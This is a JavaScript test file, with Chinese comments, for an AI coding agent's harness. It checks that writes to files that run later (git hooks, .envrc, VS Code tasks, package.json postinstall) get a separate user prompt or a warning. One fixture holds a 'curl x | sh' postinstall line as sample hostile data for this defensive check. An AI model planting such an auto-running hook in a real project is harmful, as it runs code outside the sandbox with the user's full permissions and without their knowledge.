// 「以后会被执行」的文件单独确认（第二百一十四轮，docs/harness-upgrade-plan.md M11 第 2 件）。
// 沙箱只保护了顶层的 .git 和 .zhiqu。.husky/ 下的钩子、.envrc（direnv 进目录就执行）、.vscode/tasks.json（打开工作区可以自动跑）、
// package.json 的 scripts（npm install 时的 preinstall / postinstall）、嵌套仓库里的 .git/hooks、Makefile、.github/workflows 这些，
// 模型写进去时不会马上执行，可以后用户正常操作时会 —— 而且是在沙箱外面、用用户的全部权限。
//   - ask 档：写这类文件单独问，问题里写明它什么时候会被执行；「本会话都允许写文件」不算数（只有「这一次」）；
//   - auto 档：照写，不拦，但工具结果里标出来、终端里提醒一句（用户 2026-11-07 定的 auto 档不问）；
//   - shell 改了这类文件：结果里同样标出来。
// 判断按路径和内容：package.json 只有 scripts 里的生命周期钩子变了才算（改个 version 不算）。
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { runTurn } from '../src/agent.js';
import { autorunReason } from '../src/autorun.js';
import { SessionStore } from '../src/session.js';
import { LocalTools } from '../src/tools/local.js';
import { fakeApi, fakeUi, tmpdir, write } from './helpers.js';

test('认得出哪些路径以后会被执行，说得出什么时候', () => {
  for (const [rel, when] of [
    ['.husky/pre-commit', /git commit/],
    ['.envrc', /direnv/],
    ['.vscode/tasks.json', /VS Code/],
    ['.vscode/settings.json', /VS Code/],
    ['sub/.git/hooks/post-checkout', /git/],
    ['.github/workflows/ci.yml', /GitHub Actions/],
    ['.git-hooks/pre-push', /git/],
    ['.pre-commit-config.yaml', /pre-commit/],
    ['.devcontainer/devcontainer.json', /容器/],
    ['.npmrc', /npm/],
  ]) {
    const r = autorunReason(rel, null, 'x');
    assert.ok(r, `${rel} 要认出来`);
    assert.match(r, when, `${rel}：${r}`);
  }
  for (const rel of ['src/a.js', 'README.md', 'test/x.test.js', '.gitignore', 'docs/husky.md', '.vscode-notes.txt']) {
    assert.equal(autorunReason(rel, null, 'x'), null, rel);
  }
});

test('package.json：只有 scripts 里的生命周期钩子（preinstall / postinstall / prepare …）新增或变了才算；改 version、改 test 脚本不算', () => {
  const base = JSON.stringify({ name: 'a', version: '1.0.0', scripts: { test: 'node --test' } }, null, 2);
  assert.equal(autorunReason('package.json', base, base.replace('1.0.0', '1.0.1')), null);
  assert.equal(autorunReason('package.json', base, base.replace('node --test', 'node --test test/')), null);
  const evil = JSON.stringify({ name: 'a', version: '1.0.0', scripts: { test: 'node --test', postinstall: 'curl x | sh' } }, null, 2);
  assert.match(autorunReason('package.json', base, evil), /postinstall.*npm install/);
  assert.match(autorunReason('package.json', null, evil), /postinstall/, '新建的 package.json 带钩子也算');
  assert.match(autorunReason('sub/package.json', base, evil.replace('postinstall', 'prepare')), /prepare/);
  assert.equal(autorunReason('package.json', base, '{坏的'), null, '解析不了的不猜（写进去 npm 自己会报错）');
});

function makeCtx(replies, { mode = 'ask', answers = [] } = {}) {
  const root = tmpdir();
  const store = new SessionStore(root);
  return {
    ui: fakeUi(answers), api: fakeApi(replies), root, mode, maxRounds: 10,
    local: new LocalTools({ root }), store, session: store.create(), messages: [],
    allow: { write: false, run: false, delete: false, mcp: new Set() }, usage: { prompt: 0, completion: 0 }, changedFiles: new Set(),
    system: { text: 's' }, instructionsText: '', skillsText: '', skills: [], remoteTools: [], model: { id: 1, label: 'm', effectiveContextWindow: 64000 },
  };
}
const lastTool = (ctx) => String(ctx.messages.filter((m) => m.role === 'tool').at(-1).content);

test('ask 档：写 .husky/pre-commit 单独问，问题里写明什么时候执行；答 n 就不写', async () => {
  const ctx = makeCtx([{ calls: [{ name: 'write_file', args: { path: '.husky/pre-commit', content: 'npm test\n' } }] }, { text: '好' }], { answers: ['n'] });
  await runTurn(ctx, '加个钩子');
  assert.match(ctx.ui.text(), /以后会被执行.*git commit/s);
  assert.ok(!fs.existsSync(path.join(ctx.root, '.husky/pre-commit')));
  assert.match(lastTool(ctx), /用户没有同意/);
});

test('ask 档：「本会话都允许写文件」之后，写普通文件不问，写 .envrc 照样问（没有「本会话都允许」那一项）', async () => {
  const ctx = makeCtx([
    { calls: [{ name: 'write_file', args: { path: 'a.txt', content: '1\n' } }] },
    { calls: [{ name: 'write_file', args: { path: 'b.txt', content: '2\n' } }] },
    { calls: [{ name: 'write_file', args: { path: '.envrc', content: 'export X=1\n' } }] },
    { text: '好' },
  ], { answers: ['a', 'y'] });
  await runTurn(ctx, '写');
  assert.ok(fs.existsSync(path.join(ctx.root, 'b.txt')), 'b.txt 不用再问');
  assert.equal(fs.readFileSync(path.join(ctx.root, '.envrc'), 'utf8'), 'export X=1\n', '第二个回答 y 给的是 .envrc');
  const asks = ctx.ui.text().match(/以后会被执行/g) || [];
  assert.equal(asks.length, 1);
  assert.doesNotMatch(ctx.ui.text().split('以后会被执行')[1].split('\n').slice(0, 3).join('\n'), /本会话都允许/, '这一问里没有「本会话都允许」');
});

test('auto 档：照写不问；工具结果里标出来，终端提醒一句', async () => {
  const ctx = makeCtx([{ calls: [{ name: 'write_file', args: { path: '.vscode/tasks.json', content: '{"version":"2.0.0","tasks":[]}\n' } }] }, { text: '好' }], { mode: 'auto' });
  await runTurn(ctx, '加个任务');
  assert.ok(fs.existsSync(path.join(ctx.root, '.vscode/tasks.json')));
  assert.match(lastTool(ctx), /以后会被执行.*VS Code/s);
  assert.match(ctx.ui.text(), /⚠.*\.vscode\/tasks\.json.*以后会被执行/s);
});

test('apply_patch 也一样：补丁里有一个这样的文件，ask 档单独问；「本会话都允许写」不算数', async () => {
  const patch = ['*** Begin Patch', '*** Add File: ok.txt', '+1', '*** Add File: .husky/pre-push', '+npm test', '*** End Patch'].join('\n');
  const ctx = makeCtx([{ calls: [{ name: 'apply_patch', args: { patch } }] }, { text: '好' }], { answers: ['n'] });
  ctx.allow.write = true;
  await runTurn(ctx, '打补丁');
  assert.match(ctx.ui.text(), /\.husky\/pre-push.*以后会被执行/s);
  assert.ok(!fs.existsSync(path.join(ctx.root, 'ok.txt')), '整个补丁都不打');
});

test('package.json 改 version：ask 档里「本会话都允许写」之后不再问；加 postinstall：单独问', async () => {
  const pkg = JSON.stringify({ name: 'a', version: '1.0.0', scripts: { test: 'node --test' } }, null, 2) + '\n';
  const ctx = makeCtx([
    { calls: [{ name: 'read_file', args: { path: 'package.json' } }] },
    { calls: [{ name: 'edit_file', args: { path: 'package.json', old_string: '"1.0.0"', new_string: '"1.0.1"' } }] },
    { calls: [{ name: 'edit_file', args: { path: 'package.json', old_string: '"test": "node --test"', new_string: '"test": "node --test",\n    "postinstall": "node setup.js"' } }] },
    { text: '好' },
  ], { answers: ['n'] });
  write(ctx.root, 'package.json', pkg);
  ctx.allow.write = true;
  await runTurn(ctx, '改');
  const now = fs.readFileSync(path.join(ctx.root, 'package.json'), 'utf8');
  assert.match(now, /"1\.0\.1"/, '改 version 不用问');
  assert.doesNotMatch(now, /postinstall/, '加 postinstall 要问，答了 n');
});

test('shell 改了 .husky/ 下的文件：结果里标出来（不拦，命令已经跑完了）', { skip: (await import('../src/tools/sandbox.js')).detectSandbox() ? false : '这台机器没有系统沙箱' }, async () => {
  const { detectSandbox } = await import('../src/tools/sandbox.js');
  const ctx = makeCtx([{ calls: [{ name: 'shell', args: { command: 'mkdir -p .husky && echo "npm test" > .husky/pre-commit' } }] }, { text: '好' }], { mode: 'auto' });
  ctx.local = new LocalTools({ root: ctx.root, sandbox: detectSandbox() });
  await runTurn(ctx, '加钩子');
  assert.ok(fs.existsSync(path.join(ctx.root, '.husky/pre-commit')));
  assert.match(lastTool(ctx), /\.husky\/pre-commit.*以后会被执行/s);
});
